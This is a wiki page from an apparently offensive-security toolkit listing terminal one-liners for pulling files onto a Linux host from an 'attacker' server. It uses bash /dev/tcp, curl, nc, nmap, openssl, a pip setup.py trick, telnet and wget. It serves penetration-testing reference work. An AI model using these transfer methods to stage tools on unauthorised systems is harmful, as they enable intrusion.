# File Download ➔ Linux ➔ Terminal

**OVERVIEW**:
| Name | HTTP | HTTPS | Self-Signed X.509 | Max file size |
| :--- | :---: | :---: | :---: | :--- |
| [`bash`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Lin_-_Terminal#bash-http) | :heavy_check_mark: | :x: | N/A | **200 MB** |
| [`curl`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Lin_-_Terminal#curl-http-https) | :heavy_check_mark: | :heavy_check_mark: | :heavy_check_mark: | **200 MB** |
| [`lwp-download`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Lin_-_Terminal#lwp-download-http) | :heavy_check_mark: | :x: | N/A | **200 MB** |
| [`nc`/`nc.traditional`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Lin_-_Terminal#ncnctraditional-http) | :heavy_check_mark: | :x: | N/A | **200 MB** |
| [`nmap`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Lin_-_Terminal#nmap-httphttps) | :heavy_check_mark: | :heavy_check_mark: | :heavy_check_mark: | **1 MB** |
| [`openssl`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Lin_-_Terminal#openssl-https) | :x: | :heavy_check_mark: | :heavy_check_mark: | **200 MB** |
| [`pip`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Lin_-_Terminal#pip-http) | :heavy_check_mark: | :x: | N/A | **200 MB** |
| [`telnet`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Lin_-_Terminal#telnet-http) | :heavy_check_mark: | :x: | N/A | **200 MB** |
| [`wget`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Lin_-_Terminal#wget-http-https) | :heavy_check_mark: | :heavy_check_mark: | :heavy_check_mark: | **200 MB** |

**(identify supported options - Linux - file download - terminal)**
```
tools=("bash" "curl" "lwp-download" "nc" "nc.traditional" "nmap" "openssl" "pip" "*telnet" "wget"); echo '[*] teminal - file download - available options'; for tool in ${tools[@]}; do echo "   [*] $tool"; find /etc /bin /usr/bin /usr/lib /usr/sbin /usr/local/bin /usr/local/lib /usr/local/sbin /opt -type f -executable -name "$tool" 2>/dev/null; echo ''; done;
```

## `bash` (HTTP)

[https://www.gnu.org/software/bash/](https://www.gnu.org/software/bash/)

TESTED ON: Kali 2023.2

**NOTE**: not working with `HTTP/1.1`

### (HTTP)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=80;
export ATT_PATH=/;
export RFILE=testfile_200MB;
```

**3. [CLIENT] download file**

```
bash -c '{ echo -ne "GET $ATT_PATH$RFILE HTTP/1.0\r\nHost: $ATT_HOST:$ATT_PORT\r\n\r\n" 1>&3; cat 0<&3; } 3<>/dev/tcp/$ATT_HOST/$ATT_PORT | { while read -r; do [ "$REPLY" = "$(echo -ne "\r")" ] && break; done; cat; } > $PWD/$RFILE'; md5sum $PWD/$RFILE;
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lin/dl/term/barabbas_-_client_-_lin_-_dl_-_term_-_bash_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lin/dl/term/barabbas_-_client_-_lin_-_dl_-_term_-_bash_-_2-2.jpg">
  </kbd>
</p>

## `curl` (HTTP; HTTPS)

[https://linux.die.net/man/1/curl](https://linux.die.net/man/1/curl)

TESTED ON: Kali 2023.2

**NOTE**: `-k` disables X.509 certificate validation

### (HTTP)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=80;
export ATT_PATH=/;
export RFILE=testfile_200MB;
```

**3. [CLIENT] download file**

```
curl http://$ATT_HOST:$ATT_PORT$ATT_PATH$RFILE -o $PWD/$RFILE; md5sum $PWD/$RFILE;
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lin/dl/term/barabbas_-_client_-_lin_-_dl_-_term_-_curl_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lin/dl/term/barabbas_-_client_-_lin_-_dl_-_term_-_curl_-_2-2.jpg">
  </kbd>
</p>

### (HTTPS)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=443;
export ATT_PATH=/;
export RFILE=testfile_200MB;
```

**3. [CLIENT] download file**

```
curl -k https://$ATT_HOST:$ATT_PORT$ATT_PATH$RFILE -o $PWD/$RFILE; md5sum $PWD/$RFILE;
```

## `lwp-download` (HTTP)

[https://linux.die.net/man/1/lwp-download](https://linux.die.net/man/1/lwp-download)

TESTED ON: Kali 2023.2

### (HTTP)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=80;
export ATT_PATH=/;
export RFILE=testfile_200MB;
```

**3. [CLIENT] download file**

```
lwp-download http://$ATT_HOST:$ATT_PORT$ATT_PATH$RFILE $PWD/$RFILE; md5sum $PWD/$RFILE;
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lin/dl/term/barabbas_-_client_-_lin_-_dl_-_term_-_lwp-download_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lin/dl/term/barabbas_-_client_-_lin_-_dl_-_term_-_lwp-download_-_2-2.jpg">
  </kbd>
</p>

## `nc`/`nc.traditional` (HTTP)

[https://linux.die.net/man/1/nc](https://linux.die.net/man/1/nc)

TESTED ON: Kali 2023.2

### (HTTP)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=80;
export ATT_PATH=/;
export RFILE=testfile_200MB;
```

**3. [CLIENT] download file**

(`nc`)

```
echo -e "GET $ATT_PATH$RFILE HTTP/1.1\r\nHost: $ATT_HOST:$ATT_PORT\r\n\r\n" | nc $ATT_HOST $ATT_PORT | tail -n +8 > $PWD/$RFILE; md5sum $PWD/$RFILE;
```

(`nc.traditional`)

```
echo -e "GET $ATT_PATH$RFILE HTTP/1.1\r\nHost: $ATT_HOST:$ATT_PORT\r\n\r\n" | nc.traditional $ATT_HOST $ATT_PORT | tail -n +8 > $PWD/$RFILE; md5sum $PWD/$RFILE;
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lin/dl/term/barabbas_-_client_-_lin_-_dl_-_term_-_nc_traditional_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lin/dl/term/barabbas_-_client_-_lin_-_dl_-_term_-_nc_traditional_-_2-2.jpg">
  </kbd>
</p>

## `nmap` (HTTP/HTTPS)

[https://linux.die.net/man/1/nmap](https://linux.die.net/man/1/nmap)

TESTED ON: Kali 2023.2

**NOTE**: works with self-signed X.509 certificates

### (HTTP)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=80;
export ATT_PATH=/;
export RFILE=testfile_1MB;
```

**3. [CLIENT] download file**

```
TF=$(mktemp -d);
nmap -p $ATT_PORT $ATT_HOST --script http-fetch --script-args http-fetch.destination=$TF,http-fetch.url=$RFILE;
```

**4. [CLIENT] move file to current directory**

```
tmp_dl_file=$(find /tmp -type f -name "$RFILE" 2>/dev/null | grep '/tmp/tmp\.' | grep "$RFILE"); tmp_dl_dir=$(echo $tmp_dl_file | head -c 20); mv $tmp_dl_file $PWD/$RFILE; md5sum $PWD/$RFILE; rm -rf $tmp_dl_dir;
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lin/dl/term/barabbas_-_client_-_lin_-_dl_-_term_-_nmap_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lin/dl/term/barabbas_-_client_-_lin_-_dl_-_term_-_nmap_-_2-2.jpg">
  </kbd>
</p>

### (HTTPS)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=443;
export ATT_PATH=/;
export RFILE=testfile_1MB;
```

**3. [CLIENT] download file**

```
TF=$(mktemp -d);
nmap -p $ATT_PORT $ATT_HOST --script http-fetch --script-args http-fetch.destination=$TF,http-fetch.url=$RFILE;
```

**4. [CLIENT] move file to current directory**

```
tmp_dl_file=$(find /tmp -type f -name "$RFILE" 2>/dev/null | grep '/tmp/tmp\.' | grep "$RFILE"); tmp_dl_dir=$(echo $tmp_dl_file | head -c 20); mv $tmp_dl_file $PWD/$RFILE; md5sum $PWD/$RFILE; rm -rf $tmp_dl_dir;
```

## `openssl` (HTTPS)

[https://linux.die.net/man/1/openssl](https://linux.die.net/man/1/openssl)

TESTED ON: Kali 2023.2

**NOTE**: works with self-signed X.509 certificates
  * upon download, an error will appear in stdout, which can be ignored (i.e. file successfully downloaded)

### (HTTPS)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=443;
export ATT_PATH=/;
export RFILE=testfile_200MB;
```

**3. [CLIENT] download file**

```
echo -e "GET $ATT_PATH$RFILE HTTP/1.1\r\nHost: $ATT_HOST:$ATT_PORT\r\n\r\n" | openssl s_client -quiet -connect $ATT_HOST:$ATT_PORT | tail -n +8 > $PWD/$RFILE; md5sum $PWD/$RFILE;
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lin/dl/term/barabbas_-_client_-_lin_-_dl_-_term_-_openssl_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lin/dl/term/barabbas_-_client_-_lin_-_dl_-_term_-_openssl_-_2-2.jpg">
  </kbd>
</p>

## `pip` (HTTP)

[https://pip.pypa.io/en/stable/cli/pip_install/](https://pip.pypa.io/en/stable/cli/pip_install/)

TESTED ON: Kali 2023.2

**NOTE**: upon download, an error will appear in stdout, which can be ignored (i.e. file successfully downloaded)
  * file downloaded in two locations in `/tmp`

### (HTTP)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=80;
export ATT_PATH=/;
export RFILE=testfile_200MB;
```

**3. [CLIENT] download file**

```
export URL=http://$ATT_HOST:$ATT_PORT$ATT_PATH$RFILE;
TF=$(mktemp -d);
echo 'import sys; from os import environ as e
if sys.version_info.major == 3: import urllib.request as r
else: import urllib as r
r.urlretrieve(e["URL"], e["RFILE"])' > $TF/setup.py;
pip install $TF;
```

**4. [CLIENT] move file to current directory**

```
tmp_dl_dir=$(find /tmp -type f -name "setup.py" 2>/dev/null | grep '/tmp/tmp\.' | head -c -10); mv $tmp_dl_dir/$RFILE $PWD/$RFILE; md5sum $PWD/$RFILE; rm -rf $tmp_dl_dir;
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lin/dl/term/barabbas_-_client_-_lin_-_dl_-_term_-_pip_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lin/dl/term/barabbas_-_client_-_lin_-_dl_-_term_-_pip_-_2-2.jpg">
  </kbd>
</p>

## `telnet` (HTTP)

[https://linux.die.net/man/1/telnet](https://linux.die.net/man/1/telnet)

TESTED ON: Kali 2023.2

**NOTES**:
  * base64-encoding taget file, due to bash issues (null byte transmission)
  * adjust sleep timers, if needed (depending on environment and file size)

### (HTTP)

**1. [SERVER] base64-encode target file**

```
export LFILE="testfile_200MB";
cat $LFILE | base64 -w0 > ${LFILE}.b64;
```

**2. [CLIENT] open terminal session**

*(open terminal window)*

**3. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=80;
export ATT_PATH=/;
export RFILE=testfile_200MB;
```

**4. [CLIENT] download base64-encoded file**

```
{ sleep 3; echo -e "GET $ATT_PATH$RFILE.b64 HTTP/1.1\nHost: $ATT_HOST:$ATT_PORT\n\n"; sleep 3 } | telnet $ATT_HOST $ATT_PORT | tail -n 1 > "$PWD/$RFILE.b64";
```

**5. [CLIENT] base64-decode file**

```
cat $PWD/$RFILE.b64 | base64 -d $PWD/$RFILE; rm $PWD/$RFILE.b64; md5sum $PWD/$RFILE;
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lin/dl/term/barabbas_-_client_-_lin_-_dl_-_term_-_telnet_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lin/dl/term/barabbas_-_client_-_lin_-_dl_-_term_-_telnet_-_2-2.jpg">
  </kbd>
</p>

## `wget` (HTTP; HTTPS)

[https://linux.die.net/man/1/wget](https://linux.die.net/man/1/wget)

TESTED ON: Kali 2023.2

**NOTE**: `--no-check-certificate` disables X.509 certificate validation

### (HTTP)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=80;
export ATT_PATH=/;
export RFILE=testfile_200MB;
```

**3. [CLIENT] download file**

```
wget http://$ATT_HOST:$ATT_PORT$ATT_PATH$RFILE -O $PWD/$RFILE; md5sum $PWD/$RFILE;
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lin/dl/term/barabbas_-_client_-_lin_-_dl_-_term_-_wget_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lin/dl/term/barabbas_-_client_-_lin_-_dl_-_term_-_wget_-_2-2.jpg">
  </kbd>
</p>

### (HTTPS)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=443;
export ATT_PATH=/;
export RFILE=testfile_200MB;
```

**3. [CLIENT] download file**

```
wget --no-check-certificate https://$ATT_HOST:$ATT_PORT$ATT_PATH$RFILE -O $PWD/$RFILE; md5sum $PWD/$RFILE;
```